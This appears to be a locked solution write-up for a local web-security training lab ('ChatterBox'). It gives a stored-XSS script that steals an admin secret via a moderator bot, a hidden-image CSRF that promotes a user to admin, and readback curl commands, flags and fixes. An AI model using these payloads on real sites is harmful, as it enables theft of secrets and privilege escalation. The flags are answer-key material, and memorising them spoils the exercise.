# ChatterBox — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution chatterbox`.

Start with `bountylab start chatterbox` and open `http://127.0.0.1:18088`.
Sign in as `alice@test.local / Alice#2026`.

The moderator bot runs whenever you press **Ask the admin to review the
feed** (or `POST /api/report`). It visits the feed and `/attacker.html`
with an admin session in a headless browser.

---

## 1. `stored-xss-admin-bot` (critical, CWE-79, 500 points)

**Root cause:** comments are stored raw and rendered with
`<p>${c.text}</p>` (no escaping), and the admin bot executes scripts.

1. Post this comment:

```html
<script>
fetch('/api/admin/secret')
  .then(r => r.text())
  .then(t => fetch('/api/exfil', { method: 'POST', body: t, headers: { 'content-type': 'text/plain' } }))
</script>
```

2. Trigger the bot: `POST /api/report` (button on the feed).
3. Read the exfiltrated data:

```powershell
curl.exe -s http://127.0.0.1:18088/api/exfil
```

```
FLAG{st0r3d_xss_runs_1n_th3_4dm1n_b0t}
```

**Fix:** escape output, use textContent, sanitize stored HTML, set
`Content-Security-Policy`, and make the session cookie `HttpOnly`.

---

## 2. `csrf-get-promote` (high, CWE-352, 400 points)

**Root cause:** `/api/admin/promote?email=` changes state over **GET**,
authenticated only by the session cookie, with no CSRF token. The bot's
second visit (`/attacker.html`) contains:

```html
<img src="/api/admin/promote?email=alice@test.local" style="display:none">
```

1. Trigger the bot once (`POST /api/report`).
2. Now alice is an admin. Sign in as alice and open `/admin`
   (or `GET /api/admin/flags` with alice's cookie):

```powershell
curl.exe -s http://127.0.0.1:18088/api/admin/flags
```

```
FLAG{csrf_g3t_prom0t3s_th3_4tt4ck3r}
```

**Fix:** use POST with a CSRF token (double-submit or SameSite cookies),
never mutate state on GET.

---

## Flags

Submit each with `bountylab submit chatterbox <flag>`.
